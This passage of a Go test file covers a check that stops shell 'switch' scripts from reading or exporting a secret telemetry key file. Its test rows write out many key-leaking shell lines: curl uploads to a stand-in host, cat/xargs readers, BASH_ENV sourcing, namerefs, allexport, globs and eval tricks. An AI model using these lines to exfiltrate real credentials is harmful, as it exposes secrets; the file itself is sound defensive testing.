			script: keyFile + `curl -d@"${key_file}" http://x` + "\n",
			want:   true,
			why:    "curl reads the file the attached @ names and sends it as the request's body",
		},
		{
			name:   "curl's -T argument uploads the variable's file",
			script: keyFile + `curl -T "${key_file}" http://x` + "\n",
			want:   true,
			why:    "curl uploads the file -T names, so the key leaves the VM",
		},
		// The rows below are the readers a line's second simple command holds (issue #755 point 4, the reviewer's and
		// the auditor's round 3): a line holds several commands, and the one before the separator decides nothing
		// about the one after it.
		{
			name:   "a reader after a semicolon reads the variable's file",
			script: keyFile + `echo x; cat "${key_file}"` + "\n",
			want:   true,
			why:    "`;` ends the echo and starts a command of its own, and that command runs cat on the key file",
		},
		{
			name:   "a reader after && reads the variable's file",
			script: keyFile + `echo x && cat "${key_file}"` + "\n",
			want:   true,
			why:    "`&&` joins two commands, and the second one runs cat on the key file",
		},
		{
			name:   "a reader after a pipe reads the variable's file",
			script: keyFile + `printf x | cat "${key_file}"` + "\n",
			want:   true,
			why:    "`|` starts a command of its own, and that command runs cat on the key file",
		},
		{
			name:   "a reader after a printed message reads the variable's file",
			script: keyFile + `echo "$key_file" >/dev/null; cat "$key_file"` + "\n",
			want:   true,
			why:    "the first command prints the path into the null device, and the second reads the key file itself",
		},
		{
			name:   "a reader after a test joined by && reads the variable's file",
			script: keyFile + `[ -f "${key_file}" ] && cat -e "${key_file}"` + "\n",
			want:   true,
			why:    "the test's -f belongs to the test, and cat's -e argument is the reader's own operand",
		},
		{
			name:   "a reader after a test joined by || reads the variable's file",
			script: keyFile + `[ -f "${key_file}" ] || cat -s "${key_file}"` + "\n",
			want:   true,
			why:    "`||` starts a command of its own, and cat's -s argument is the reader's own operand",
		},
		{
			name:   "a tail after a test reads the variable's file",
			script: keyFile + `[ -f "${key_file}" ] && tail -f "${key_file}"` + "\n",
			want:   true,
			why:    "tail's -f names a file to follow, not the test's file mode, so tail prints the key",
		},
		{
			name:   "a grep after a test reads the variable's file",
			script: keyFile + `[ -f "${key_file}" ] && grep -f "${key_file}" /dev/null` + "\n",
			want:   true,
			why:    "grep's -f names a pattern file to read, so the line reads the key file",
		},
		{
			name:   "an unquoted command substitution reads the variable's file",
			script: keyFile + `echo $(cat "${key_file}")` + "\n",
			want:   true,
			why:    "the substitution runs a command of its own, and that command runs cat on the key file",
		},
		{
			name:   "a path printed into a pipe reaches a reader",
			script: keyFile + `echo "${key_file}" | xargs cat` + "\n",
			want:   true,
			why:    "echo prints the path into xargs, which runs cat on it, so the key reaches the pane",
		},
		{
			name:   "a printf of the path into a pipe reaches a reader",
			script: keyFile + `printf '%s\n' "${key_file}" | xargs cat` + "\n",
			want:   true,
			why:    "printf prints the path into xargs, which runs cat on it, so the key reaches the pane",
		},
		// The rows below are the printed path reaching a reader by routes other than a `|` in its own simple command
		// (issue #755 point 4, the reviewer's and the auditor's round 4): the check may only allow an assignment of the
		// path and a file test, so a line that prints it at all is refused, whatever reads the output.
		{
			name:   "a path printed inside a brace group reaches a reader",
			script: keyFile + `{ echo "${key_file}"; } | xargs cat` + "\n",
			want:   true,
			why:    "the braces group echo's command, and the `|` after them sends what echo printed to xargs, which runs cat on the path",
		},
		{
			name:   "a path printed inside a subshell reaches a reader",
			script: keyFile + `( echo "${key_file}" ) | xargs cat` + "\n",
			want:   true,
			why:    "the parentheses run echo in a subshell of their own, and the `|` after them sends its output to xargs",
		},
		{
			name:   "a path printed inside a then-branch reaches a reader",
			script: keyFile + `if :; then echo "${key_file}"; fi | xargs cat` + "\n",
			want:   true,
			why:    "the `|` after `fi` sends what the then-branch printed to xargs, which runs cat on the path",
		},
		{
			name:   "a path printed into a process substitution reaches a reader",
			script: keyFile + `echo "${key_file}" > >(xargs cat)` + "\n",
			want:   true,
			why:    "`>(...)` is a process substitution that runs xargs cat, and echo writes the path into its input",
		},
		{
			name:   "a path printed inside a process substitution reaches a reader",
			script: keyFile + `xargs cat < <(echo "${key_file}")` + "\n",
			want:   true,
			why:    "`<(...)` is a process substitution that runs echo, and xargs reads what echo printed as its input",
		},
		{
			name:   "a path printed inside a process substitution's argument reaches a reader",
			script: keyFile + `xargs -a <(printf '%s\n' "${key_file}") cat` + "\n",
			want:   true,
			why:    "xargs' -a reads the file the substitution hands it, and that file is what printf wrote there",
		},
		{
			name:   "a path printed inside a spaced process substitution reaches a reader",
			script: keyFile + `xargs cat <(echo "${key_file}")` + "\n",
			want:   true,
			why:    "xargs opens the file the substitution hands it, which holds what echo printed",
		},
		{
			name:   "a path written to a file reaches a reader on the same line",
			script: keyFile + `echo "${key_file}" >/tmp/p; xargs cat </tmp/p` + "\n",
			want:   true,
			why:    "the redirect writes the path into /tmp/p and the second command reads it back, so the key reaches the pane",
		},
		{
			name:   "a path written to a file with a spaced redirect reaches a reader on the same line",
			script: keyFile + `echo "${key_file}" > /tmp/p; xargs cat < /tmp/p` + "\n",
			want:   true,
			why:    "the spaced redirect writes the path into /tmp/p and the second command reads it back, so the key reaches the pane",
		},
		{
			name:   "a path printed by a function reaches a reader",
			script: keyFile + `f() { echo "${key_file}"; }; f | xargs cat` + "\n",
			want:   true,
			why:    "the function's body prints the path, and the `|` after its call sends what it printed to xargs",
		},
		{
			name:   "a path printf -v writes into a variable reaches a reader",
			script: keyFile + `printf -v p '%s' "${key_file}"; cat "$p"` + "\n",
			want:   true,
			why:    "printf's -v writes the path into p instead of printing it, and cat reads the key from there",
		},
		{
			name:   "an indirect expansion of a variable that names the key variable reads the file",
			script: keyFile + `n=key_file; cat "${!n}"` + "\n",
			want:   true,
			why:    "`${!n}` expands the variable whose name n holds, so it reaches the key file without spelling it",
		},
		// The rows below are an assignment of the path in front of a command (issue #755 point 4, the reviewer's and
		// the auditor's round 5): the assignment is no allowance of its own when a program follows it in the same
		// simple command, because that program is handed the key file.
		{
			name:   "an assignment of the path in front of a bash that sources it reads the file",
			script: keyFile + `BASH_ENV="${key_file}" bash -xc :` + "\n",
			want:   true,
			why:    "bash sources the file BASH_ENV names before it runs anything, and `-x` traces each line it reads, the key's own line included, into the pane",
		},
		{
			name:   "the path itself assigned in front of a bash that sources it reads the file",
			script: "BASH_ENV=/etc/shift2eu/otelcol.env bash -c 'echo \"$HONEYCOMB_API_KEY\"'\n",
			want:   true,
			why:    "bash sources the file BASH_ENV names, and the echo it runs prints the key the file holds",
		},
		{
			name:   "an assignment of the path in front of a bash after the assignment line reads the file",
			script: keyFile + `BASH_ENV="$key_file" bash -c :` + "\n",
			want:   true,
			why:    "the second line needs no path of its own: the assignment in front of bash hands the key file to a program that sources it",
		},
		{
			name:   "an assignment of the path in front of an interactive sh that sources it reads the file",
			script: keyFile + `ENV="${key_file}" sh -ic :` + "\n",
			want:   true,
			why:    "sh sources the file ENV names when it starts an interactive shell, so `-i` runs the key's lines as commands",
		},
		{
			name:   "an assignment of the path in front of env reads the file",
			script: keyFile + `key_file2="${key_file}" env` + "\n",
			want:   true,
			why:    "the check allows an assignment of the path only where no command runs, so a second name for the path in front of a program is no allowance: here env takes the path as its environment",
		},
		// The rows below are the names a line reaches the key file by without spelling it or expanding one of the
		// variables the check knows (issue #755 point 4, the reviewer's and the auditor's round 5): a nameref makes
		// one more variable hold the path, and a function defined on the line can take the test's place.
		{
			name:   "a nameref the line declares reaches the key file",
			script: keyFile + `declare -n r=key_file; cat "$r"` + "\n",
			want:   true,
			why:    "`declare -n` makes r another name for key_file, so `$r` expands to the path and cat prints the key",
		},
		{
			name:   "a local nameref the line declares reaches the key file",
			script: keyFile + `local -n r=key_file; cat "$r"` + "\n",
			want:   true,
			why:    "`local -n` declares a nameref as `declare -n` does inside a function, so cat reads the key file through r",
		},
		{
			name:   "a typeset nameref the line declares reaches the key file",
			script: keyFile + `typeset -n r=key_file; cat "$r"` + "\n",
			want:   true,
			why:    "typeset is declare's other name, so `-n r=key_file` hands cat the key file through r",
		},
		{
			name:   "a function named test that reads its argument shadows the test the check allows",
			script: keyFile + `test() { cat "$2"; }; test -f "${key_file}"` + "\n",
			want:   true,
			why:    "the line's `test` is the function it defines, which cats its second argument, so the file test prints the key",
		},
		{
			name:   "a function named [ that reads its argument shadows the test the check allows",
			script: keyFile + `[() { cat "$2"; }; [ -f "${key_file}" ]` + "\n",
			want:   true,
			why:    "bash parses a function called `[`, and the call runs it rather than the test, so the file test prints the key",
		},
		// The rows below are the two bypasses round 6 found (issue #755 point 4, the reviewer's and the auditor's round
		// 6): a bare assignment of the path is no allowance once a later word of the line exports the variable to the
		// programs the script runs, and a nameref the declaring command gives no target reaches the file when a later
		// command sets the target.
		{
			name:   "a bare assignment of the path exported to a bash that sources it reads the file",
			script: keyFile + `BASH_ENV="${key_file}"; export BASH_ENV; bash -xc :` + "\n",
			want:   true,
			why:    "`export BASH_ENV` hands the path to bash, which sources the file BASH_ENV names before it runs anything and traces the key's own line with `-x`, so an assignment whose variable a later word exports is no bare assignment the check may allow",
		},
		{
			name:   "a bare assignment of the path exported to an interactive sh that sources it reads the file",
			script: keyFile + `ENV="${key_file}"; export ENV; sh -ic :` + "\n",
			want:   true,
			why:    "`export ENV` hands the path to sh, which sources the file ENV names when it starts an interactive shell, so the key's lines run as commands",
		},
		{
			name:   "the path itself assigned and exported to a bash that sources it reads the file",
			script: `BASH_ENV=/etc/shift2eu/otelcol.env; export BASH_ENV; bash -xc :` + "\n",
			want:   true,
			why:    "the assignment spells the path in uppercase BASH_ENV and the export hands it on, so bash sources the key file; the switch's own assignments are all lowercase, and the names that make a program load a file are the uppercase ones",
		},
		{
			name:   "a nameref whose target a later command sets reaches the key file",
			script: keyFile + `declare -n r; r=key_file; cat "$r"` + "\n",
			want:   true,
			why:    "`declare -n r` declares r a nameref with no target, `r=key_file` sets the target afterwards, and `cat \"$r\"` reads the key file; the declaring command names no variable, so the check has to refuse every nameref declaration rather than the ones whose target it can read",
		},
		{
			name:   "a bare assignment of the path exported under a name of the line's own reads the file",
			script: keyFile + `k="${key_file}"; export k; bash -c :` + "\n",
			want:   true,
			why:    "`export k` puts the path in every program's environment, so the assignment is no bare assignment any more; the word k is an operand of export and holds a key variable's name, which is what part (b) of the round 6 fix refuses",
		},
		// The rows below are the export the line that assigns the path need not perform itself (issue #755 point 4,
		// the reviewer's and the auditor's round 7): a later line exports the variable, or declares it exported, and
		// that line spells no path and expands no variable, so a check that read only the lines naming the file missed
		// every one of them.
		{
			name:   "the variable the path was assigned to exported on the next line reads the file",
			script: keyFile + `export key_file` + "\n",
			want:   true,
			why:    "`export key_file` puts the path in the environment of every program the script starts after it, and the exporting line names no path and expands no variable, so only a check that reads every line reaches it",
		},
		{
			name:   "a variable assigned the expansion of the path and exported on the next line reads the file",
			script: keyFile + `k="${key_file}"` + "\n" + `export k` + "\n",
			want:   true,
			why:    "`export k` hands the path the quoted assignment put in k to every later program, and the line that exports it names the file no more than `export key_file` does",
		},
		{
			name:   "a variable assigned the bare expansion of the path and exported on the next line reads the file",
			script: keyFile + `k=$key_file` + "\n" + `export k` + "\n",
			want:   true,
			why:    "an unquoted expansion assigns the path as the quoted one does, so the export on the second line puts the key file in every later program's environment",
		},
		{
			name:   "the variable the path was assigned to declared exported on the next line reads the file",
			script: keyFile + `declare -gx key_file` + "\n",
			want:   true,
			why:    "`declare -gx` marks key_file exported as `export` does, without naming the path, so the declaration is what hands the key file to a bash that sources it",
		},
		{
			name:   "a variable assigned the expansion of the path and made readonly on the next line is refused",
			script: keyFile + `k="${key_file}"` + "\n" + `readonly k` + "\n",
			want:   true,
			why:    "`readonly k` exports nothing, so nothing reads the key through it, but the check refuses it as it refuses `export k`: the switch marks none of its variables readonly, and a line that takes a name out of the script's hands is worth the refusal (PRD #646 decisions 2 and 5)",
		},
		// The rows below are the uses a per-line guard cannot see (issue #777 point 2): an attribute that exports the
		// path without the exporting word, a builtin the check does not name, a glob over the folder, the command a
		// string builds, and the value that crosses a line. Each one reaches the key with no line that spells it in
		// one of the two shapes the switch is allowed, so the check has to read the script's structure rather than
		// its lines alone.
		{
			name:   "set -a makes a later assignment of the path exported, and a bash runs with it",
			script: keyFile + "set -a\nk=\"${key_file}\"\nbash -c :\n",
			want:   true,
			why:    "`set -a` marks every later assignment exported, so `k=\"${key_file}\"` hands the path to every program the script starts, as `export k` would, and the assignment is no bare assignment the check may allow (issue #777)",
		},
		// An assignment in front of the builtin is that command's environment to bash, and the builtin still runs: an
		// allexport turned on behind a variable, bare or behind `command`, exports every assignment after it, the
		// switch's own line that assigns the path included (issue #777, the reviewer's finding 3).
		{
			name:   "an assignment in front of set -a still turns allexport on",
			script: "FOO=1 set -a\n" + keyFile + "bash -c :\n",
			want:   true,
			why:    "bash runs the builtin `set` with FOO in its environment and keeps the allexport it turned on, so the assignment of the path on the next line leaves the script's environment for every program it starts, which a check that reads a simple command's first word alone misses (issue #777, the reviewer's finding 3)",
		},
		{
			name:   "an assignment in front of command set -a still turns allexport on",
			script: "FOO=1 command set -a\n" + keyFile + "bash -c :\n",
			want:   true,
			why:    "`command` runs the builtin `set` and leaves the allexport on as the bare word does, so the assignment of the path is exported although the line names neither `set` first nor `export` at all (issue #777, the reviewer's finding 3)",
		},
		{
			name:   "an assignment in front of builtin set -a still turns allexport on",
			script: "FOO=1 builtin set -a\n" + keyFile + "bash -c :\n",
			want:   true,
			why:    "`builtin` runs the builtin `set` as plainly as the bare word does, so an assignment in front of the pair is that command's environment and leaves the allexport on: a check that reads the first word alone sees the assignment and misses the builtin behind it (issue #777, the audit's L4)",
		},
		{
			name:   "a command prefix does not stop export from handing the path on",
			script: keyFile + "command export key_file\n",
			want:   true,
			why:    "`command export` runs the builtin `export` as plainly as the bare word does, so the path reaches every later program's environment, and a check that reads the first word alone misses it (issue #777)",
		},
		{
			name:   "a command-prefixed export of a variable holding the path",
			script: keyFile + "k=\"${key_file}\"\ncommand export k\n",
			want:   true,
			why:    "the second line names no path and no expansion, and its first word is `command`, so the path reaches every later program's environment unseen (issue #777)",
		},
		{
			name:   "a builtin prefix does not stop declare from declaring a nameref",
			script: keyFile + `builtin declare -n r=key_file; cat "$r"` + "\n",
			want:   true,
			why:    "`builtin declare -n r=key_file` declares the nameref as the bare `declare` does, so `cat \"$r\"` reads the key file whatever word stands in front of the declaration (issue #777)",
		},
		{
			name:   "a glob over the folder reads the key file",
			script: "cat /etc/shift2eu/otelcol.e*\n",
			want:   true,
			why:    "`otelcol.e*` is the key file to the shell, whichever file of that name the folder holds, so a check that compares the path's text against the one spelling of the name reads nothing (issue #777)",
		},
		{
			name:   "the command eval builds reads the key file",
			script: keyFile + "n=key_file\neval \"cat \\\"\\$$n\\\"\"\n",
			why:    "eval resolves the escaped expansion when it runs the command it built, so `cat \"$key_file\"` runs on the last line although no line spells the path or its expansion: the command's text is the shell's to build, not the check's to read (issue #777)",
			want:   true,
		},
		{
			name:   "a path built on one line and read on a later one through a new name",
			script: keyFile + "a=/etc/shift2eu/otelcol\nk=\"$a.env\"\ncat \"$k\"\n",
			want:   true,
			why:    "the folder and the suffix are joined on the second line, so no line spells the path the read names, and the value crosses three lines: a guard that follows one line at a time follows none of them (issue #777)",
		},
		// The rows below are the export forms the rule names but the table never tried (issue #777 point 2, the
		// audit's L5): every one of them marks the assignment of the path exported, so the path reaches the environment
		// of every program the script starts after it, and each form is a word the switch never writes.
		{
			name:   "set -o allexport makes the assignment of the path exported",
			script: "set -o allexport\n" + keyFile + "bash -c :\n",
			want:   true,
			why:    "`set -o allexport` marks every later assignment exported as `set -a` does, so the first line's path reaches the environment of every program the script starts after it, and the assignment line is the shape the check allows on its own (issue #777)",
		},
		{
			name:   "an assignment in front of set -o allexport still turns allexport on",
			script: "FOO=1 set -o allexport\n" + keyFile + "bash -c :\n",
			want:   true,
			why:    "the assignment is the builtin's environment and `set -o allexport` runs as the bare form does, so the check has to read past the assignment words to the command they prefix, or the path's next assignment is exported unseen (issue #777, the audit's L4)",
		},
		{
			name:   "a combined set flag that holds the allexport attribute",
			script: "set -ea\n" + keyFile + "bash -c :\n",
			why:    "`set -ea` is `set -e` and `set -a` in one word, so it exports the path as `set -a` does while the check reads the word `set` alone (issue #777)",
			want:   true,
		},
		{
			name:   "declare -x of a variable holding the path on one line",
			script: keyFile + `declare -x k="${key_file}"; bash -c :` + "\n",
			want:   true,
			why:    "`declare -x k` puts the path the assignment names in every later program's environment, so the line that declares it exported is the read (issue #777)",
		},
		{
			name:   "typeset -x of a variable holding the path on one line",
			script: keyFile + `typeset -x k="${key_file}"; bash -c :` + "\n",
			want:   true,
			why:    "typeset is declare's other name, so `-x` marks the variable exported as `declare -x` does (issue #777)",
		},
		{
			name:   "local -x of a variable holding the path on one line",
			script: keyFile + `f() { local -x k="${key_file}"; bash -c :; }; f` + "\n",
			want:   true,
			why:    "`local -x` marks the variable exported as `declare -x` does, and the exported path reaches the bash the function starts (issue #777)",
		},
		{
			name:   "a backslash before the exporting builtin",
			script: keyFile + "\\export key_file\n",
			want:   true,
			why:    "the backslash escapes nothing, so the word is `export` to the shell and the path reaches every later program's environment (issue #777)",
		},
		{
			name:   "an exporting builtin in single quotes",
			script: keyFile + "'export' key_file\n",
			want:   true,
			why:    "the quotes are removed before the shell looks the word up, so the line runs the builtin `export` (issue #777)",
		},
		{
			name:   "the exporting builtin behind builtin",
			script: keyFile + "builtin export key_file\n",
			want:   true,
			why:    "`builtin export` runs the builtin `export`, so the path reaches every later program's environment whatever word stands in front of it (issue #777)",
		},
		{
			name:   "the exporting builtin behind command -p",
			script: keyFile + "command -p export key_file\n",
			want:   true,
			why:    "`command -p` runs the builtin `export` as `command export` does, so a check that reads the first word alone misses it (issue #777)",
		},
		{
			name:   "the path in front of env",
			script: keyFile + `env k="${key_file}" bash -c :` + "\n",
			want:   true,
			why:    "env takes the assignment as its own environment, so bash starts with the path in its environment whether or not the path was exported (issue #777)",
		},
		// The rows below are the spellings of the path that reach the same file without holding its literal text (issue
		// #777 point 2, the audit's L5): a folder and a bare name, a character class, a glob, a doubled or dotted
		// separator, a broken pair of quotes, and a brace expansion. Each one names the key file to the shell, so a check
		// that compares a word against the whole path alone reads none of them.
		{
			name:   "a cd into the folder and the file's bare name",
			script: "cd /etc/shift2eu && cat otelcol.env\n",
			want:   true,
			why:    "the second command names the key file by the bare name the folder holds, and the shell resolves it against the folder the first command entered (issue #777)",
		},
		{
			name:   "a character class in place of a letter",
			script: "cat /etc/shift2eu/otelcol.[e]nv\n",
			want:   true,
			why:    "`[e]` is `e` to bash, so the glob names the key file (issue #777)",
		},
		{
			name:   "a question mark in place of a letter",
			script: "cat /etc/shift2eu/otelcol.?nv\n",
			want:   true,
			why:    "`?` is any one character, so the glob names the key file among whatever the folder holds (issue #777)",
		},
		{
			name:   "a glob over the folder's whole contents",
			script: "cat /etc/shift2eu/*\n",
			want:   true,
			why:    "the glob names every file of the folder, the key file among them, so the read prints the key (issue #777)",
		},
		{
			name:   "a doubled separator in the path",
			script: "cat /etc//shift2eu/otelcol.env\n",
			want:   true,
			why:    "the shell resolves `//` as `/`, so the word names the key file whichever text the check compares (issue #777)",
		},
		{
			name:   "a dot segment in the path",
			script: "cat /etc/./shift2eu/otelcol.env\n",
			want:   true,
			why:    "the shell resolves `/./` as `/`, so the word names the key file whichever text the check compares (issue #777)",
		},
		{
			name:   "a pair of quotes inside the path",
			script: `cat "/etc/shift2eu/otelcol"".env"` + "\n",
			want:   true,
			why:    "bash joins the parts the quotes break into one word, `/etc/shift2eu/otelcol.env`, so the read prints the key (issue #777)",
		},
		{
			name:   "a brace expansion of the file's suffix",
			script: "cat /etc/shift2eu/otelcol.{env,}\n",
			want:   true,
			why:    "bash expands the brace to `otelcol.env`, the key file, so the read prints the key (issue #777)",
		},
		// The rows below are the file tests' other operators (issue #777 point 2, the audit's L5): the check allows the
		// existence test `-f` alone, which is the switch's, so a test of another attribute of the same file is refused
		// as `[[ -f ... ]]` is, rather than widening what a line may do with the file.
		{
			name:   "the existence test of the variable the path was assigned to",
			script: keyFile + `[ -f "${key_file}" ] && bash -c :` + "\n",
			want:   false,
			why:    "the switch tests the file with `-f` and nothing else, so the check has to keep allowing the one operator the switch uses",
		},
		{
			name:   "a readability test of the variable the path was assigned to",
			script: keyFile + `[ -r "${key_file}" ] && bash -c :` + "\n",
			want:   true,
			why:    "`-r` is no test the switch makes, so the line is refused as `[[ -f ... ]]` is: only `-f` is allowed (issue #777)",
		},
		{
			name:   "a non-empty test of the variable the path was assigned to",
			script: keyFile + `[ -s "${key_file}" ] && bash -c :` + "\n",
			want:   true,
			why:    "`-s` is no test the switch makes, so the line is refused as `[[ -f ... ]]` is: only `-f` is allowed (issue #777)",
		},
		{
			name:   "an existence test of the variable the path was assigned to with -e",
			script: keyFile + `[ -e "${key_file}" ] && bash -c :` + "\n",
			want:   true,
			why:    "`-e` is no test the switch makes, so the line is refused as `[[ -f ... ]]` is: only `-f` is allowed (issue #777)",
		},
		// The rows below are what the check still lets through, and refuses to refuse (issue #755 point 4, the
		// reviewer's and the auditor's round 5).
		{
			name:   "a bare assignment of the path runs no command",
			script: "key_file=/etc/shift2eu/otelcol.env\n",
			want:   false,
			why:    "the switch's own first line assigns the path and runs nothing with it, so the check may not refuse an assignment no program follows",
		},
		{
			name:   "a [[ file test is no test the check allows",
			script: keyFile + `[[ -f "${key_file}" ]]` + "\n",
			want:   true,
			why:    "the check allows `[` and `test` alone, and the switch uses neither `[[` nor any other spelling, so the doubled bracket stays refused rather than widening what a line may do with the file",
		},
		{
			name:   "a word that only holds a program's name as a substring",
			script: `[ -f "/srv/overhead/otelcol.env" ]` + "\n",
			want:   false,
			why:    "overhead holds head without running it, so the line only tests the file the word's path names",
		},
		{
			name:   "a word that only holds read as a substring",
			script: `[ -f "/srv/thread/otelcol.env" ]` + "\n",
			want:   false,
			why:    "the line's thread holds read without reading anything: a check that read the text rather than the words refuses it",
		},
		{
			name:   "a word that only holds source as a substring",
			script: `[ -f "/srv/resource/otelcol.env" ]` + "\n",
			want:   false,
			why:    "resource holds source without sourcing anything, so the line only tests the file the word's path names",
		},
		{
			name:   "a redirection of another command's output to the null device",
			script: "[ -f \"/etc/shift2eu/otelcol.env\" ] && systemctl is-active otelcol >/dev/null 2>&1\n",
			want:   false,
			why:    "the line only tests that the file is there and hides systemctl's output: >/dev/null and 2>&1 redirect into the null device, not into or out of the key file",
		},
		{
			name:   "a redirection with a space before its null device",
			script: keyFile + `[ -f "${key_file}" ] > /dev/null` + "\n",
			want:   false,
			why:    "the bare > takes the next word, /dev/null, as its target, so the line only tests the file and hides the test's own output",
		},
		{
			name:   "the key file named in a comment",
			script: "# the switch only tests /etc/shift2eu/otelcol.env\n",
			want:   false,
			why:    "a comment runs nothing, so a line the shell never runs reads no file",
		},
		{
			name:   "the shape the switch has: the variable tested for its existence only",
			script: "key_file=\"${SHIFT2EU_OTELCOL_ENV:-/etc/shift2eu/otelcol.env}\"\nif [ -f \"${key_file}\" ]; then :; fi\n",
			why:    "the switch must be able to ask whether the file is there without being refused",
		},
		{
			name:   "the shape the switch has: the test's file opened by no command after it",
			script: keyFile + `if [ -f "${key_file}" ]; then` + "\n",
			why:    "dev/telemetry-switch.sh:238 asks whether the file is there, and the separator after the test opens no reader",
		},
		{
			name:   "a variable that holds no path to the key",
			script: "dropin=\"${HOME}/telemetry.conf\"\ncat \"${dropin}\"\n",
			why:    "a script reads its drop-in, and the check may not refuse every variable it holds",
		},
	}

	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			t.Parallel()

			problems := telemetryKeyFileReadProblems(tc.script)

			switch {
			case tc.want && len(problems) == 0:
				t.Errorf("telemetryKeyFileReadProblems reports nothing for a script that reads the key file (%s), so the check that keeps the key in one process does not bite:\n%s",
					tc.why, tc.script)
			case !tc.want && len(problems) > 0:
				t.Errorf("telemetryKeyFileReadProblems reports %v for a script that reads no key file (%s): the check would refuse a legitimate switch (PRD #646 decisions 2 and 5)\n%s",
					problems, tc.why, tc.script)
			}
		})
	}
}

// telemetryKeyFileLine is one logical line of a switch script: its text with the backslash-newline continuations
// joined and its comment dropped, and the physical line it starts on, for a failure message.
type telemetryKeyFileLine struct {
	number int
	text   string
}

// telemetryKeyFileVMPath is the key file's path in the VM. A word names the key file when it holds the whole path, and
// also when it holds the path cut short anywhere after `/etc/`, where the text that follows is no part of a literal
// path (a glob, an expansion, a quote, the word's end): such a word spells the rest of the path some other way, as
// `/etc/shift2eu/otelcol.e*` and `a=/etc/shift2eu/otelcol` with a later `"$a.env"` do (issue #777).
const telemetryKeyFileVMPath = "/etc/shift2eu/otelcol.env"

// telemetryKeyFileAssignment matches the one shape a line may assign the key file's path in, which is the shape of the
// switch's own first line: the whole line is one assignment to a lowercase name, and its value is the path itself, bare
// or in double quotes, or `${SHIFT2EU_OTELCOL_ENV:-<path>}`, the path the tests move. Group 1 is the name; groups 2
// and 5 are the quotes, groups 3 and 4 the default expansion's opening and closing brace, each pair present together or
// not at all.
var telemetryKeyFileAssignment = regexp.MustCompile(`^([a-z_][a-z0-9_]*)=("?)(\$\{` + telemetryKeyFileEnv + `:-)?` +
	regexp.QuoteMeta(telemetryKeyFileVMPath) + `(\}?)("?)$`)

// telemetryKeyFileNullRedirect matches a word that sends a stream of the test command to the null device or duplicates
// one descriptor onto another, as `>/dev/null`, `2>/dev/null` and `2>&1` do: the one kind of redirection the existence
// test may carry, since none of them reads or writes the key file.
var telemetryKeyFileNullRedirect = regexp.MustCompile(`^[0-9]*(>|>>|&>)(/dev/null|&[0-9]+)$`)

// telemetryKeyFileSpacedRedirect matches a redirection operator with no target of its own, as the `>` of `> /dev/null`
// is: the null device has to be the word after it.
var telemetryKeyFileSpacedRedirect = regexp.MustCompile(`^[0-9]*(>|>>|&>)$`)

// telemetryShellIdentifier matches a word that can be a shell function's name.
var telemetryShellIdentifier = regexp.MustCompile(`^[A-Za-z_][A-Za-z0-9_]*$`)

// telemetryShellAssignmentWord matches a word bash reads as an assignment in front of a simple command: a name the
// shell's own quoting has not touched, then `=` and any value (issue #777).
var telemetryShellAssignmentWord = regexp.MustCompile(`^[A-Za-z_][A-Za-z0-9_]*=`)

// telemetryKeyFileReadProblems returns one message per line of a switch script that names the key file in any shape but
// the two the switch itself uses (CLAUDE.md rule 3, PRD #646 decisions 2 and 5, issue #777): the switch asks whether the
// file is there and does nothing more with it. The rule is structural, not a list of readers or of the shell's ways to
// hand a name on: a line names the key file when one of its words holds the path, a part of the path after `/etc/` cut
// short by a glob, an expansion, a quote or the word's end, the variable SHIFT2EU_OTELCOL_ENV, an indirect expansion
// `${!`, or the name of a variable the script assigned the path to, bare or expanded. Such a line is allowed in exactly
// two shapes:
//
//   - the whole line is an assignment of the path to a lowercase name, telemetryKeyFileAssignment's shape, the shape of
//     the switch's first line; the name becomes a key variable;
//   - every simple command on the line that names the key file is the existence test `[ -f <word> ]` or
//     `test -f <word>`, after the keywords if, elif, while, until or !, with no other word but a redirection to the
//     null device or a descriptor, and the line defines no function.
//
// Anything else that names the key file is a problem, whatever it would do: an export (`export`, `command export`,
// `declare -x`, `set -a` and a later assignment), a nameref (`declare -n r=key_file`, `builtin declare -n`), a copy of
// the variable under a new name, a glob, an indirection eval runs, a reader of any name. The rule needs no parser
// because it never asks what a command does with the name, only whether the line is one of the two shapes. One line
// names no path and is still a problem: in a script that assigns the path, a `set` that turns allexport on (`set -a`,
// `set -ea`, `set -o allexport`, wherever it stands) exports the allowed assignment itself (the audit's L5).
func telemetryKeyFileReadProblems(text string) []string {
	lines := telemetryKeyFileLines(text)

	// keyVariables holds the names a line of the first allowed shape assigns the path to. They are read before any line
	// is judged, so a use above the assignment is a use as well.
	keyVariables := map[string]struct{}{}
	assignments := map[int]bool{}

	for i, line := range lines {
		if name, ok := telemetryKeyFileAssignedName(line.text); ok {
			keyVariables[name] = struct{}{}
			assignments[i] = true
		}
	}

	var problems []string

	for i, line := range lines {
		if assignments[i] {
			continue
		}

		words := telemetryShellWords(line.text)

		// A line that turns allexport on exports every later assignment, the allowed one of the path included, and it
		// names no path of its own: it is a problem in any script that assigns the path, wherever it stands (issue #777,
		// the audit's L5).
		if len(keyVariables) > 0 {
			if word, on := telemetryAllExportOn(words); on {
				problems = append(problems, fmt.Sprintf("line %d turns allexport on with %q: %q. Every later assignment is then exported, the key file's path among them, so the path reaches the environment of every program the script starts; the switch never turns it on (CLAUDE.md rule 3, PRD #646 decisions 2 and 5, issue #777)",
					line.number, word, strings.TrimSpace(line.text)))

				continue
			}
		}

		if word, allowed := telemetryKeyFileExistenceTestOnly(words, keyVariables); !allowed {
			problems = append(problems, fmt.Sprintf("line %d names the key file in %q outside the two shapes the switch uses: %q. A line may only assign the path to a lowercase name, the whole line one assignment, or test that the file exists, in `[ -f <file> ]` or `test -f <file>`; anything else - a reader, a copy of the name, an export, a nameref, a glob, an eval - can put the Honeycomb ingest key in a log, a pane or a process's environment (CLAUDE.md rule 3, PRD #646 decisions 2 and 5, issue #777)",
				line.number, word, strings.TrimSpace(line.text)))
		}
	}

	return problems
}

// telemetryAllExportOn returns the word that turns the shell's allexport attribute on in one line, and whether one
// does: a `set` (bare, quoted, escaped, or after `builtin` or `command`) with a one-dash flag word that holds `a`
// (`-a`, `-ea`, `-euao`), or with `-o allexport`, also after a flag word that ends in `o` (`-eo allexport`). A `--`
// ends set's options.
func telemetryAllExportOn(words []string) (string, bool) {
	for start := 0; start <= len(words); {
		end := start
		for end < len(words) && !telemetryKeyFileSeparator(words[end]) {
			end++
		}

		if word, on := telemetryAllExportCommand(words[start:end]); on {
			return word, true
		}

		start = end + 1
	}

	return "", false
}

// telemetryAllExportCommand reports whether one simple command is a `set` that turns allexport on, and the word that
// does.
func telemetryAllExportCommand(segment []string) (string, bool) {
	at := 0
	for at < len(segment) && telemetryKeyFileTestKeyword(segment[at]) {
		at++
	}

